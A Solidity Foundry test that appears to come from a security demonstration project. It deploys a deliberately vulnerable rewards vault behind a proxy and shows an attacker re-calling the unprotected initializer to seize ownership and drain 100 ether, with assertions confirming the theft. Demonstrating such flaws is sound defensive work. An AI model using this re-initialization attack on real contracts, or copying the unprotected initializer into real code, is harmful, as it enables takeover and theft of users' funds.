// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {VulnerableRewardsVault} from "../src/vulnerable/VulnerableRewardsVault.sol";

contract VaultAttackTest is Test {
    address treasury;
    address mallory;

    function setUp() public {
        treasury = makeAddr("treasury");
        mallory = makeAddr("mallory");
    }

    function test_AttackWorksOnVulnerableVault() public {
        VulnerableRewardsVault implementation = new VulnerableRewardsVault();
        ERC1967Proxy proxy =
            new ERC1967Proxy(address(implementation), abi.encodeCall(VulnerableRewardsVault.initialize, (treasury)));
        VulnerableRewardsVault vault = VulnerableRewardsVault(payable(address(proxy)));

        deal(address(vault), 100 ether);

        vm.startPrank(mallory);
        vault.initialize(mallory);
        vault.pay(payable(mallory), 100 ether);
        vm.stopPrank();

        assertEq(vault.owner(), mallory, "mallory took ownership");
        assertEq(mallory.balance, 100 ether, "mallory drained the vault");
        assertEq(address(vault).balance, 0, "vault is empty");
    }
}
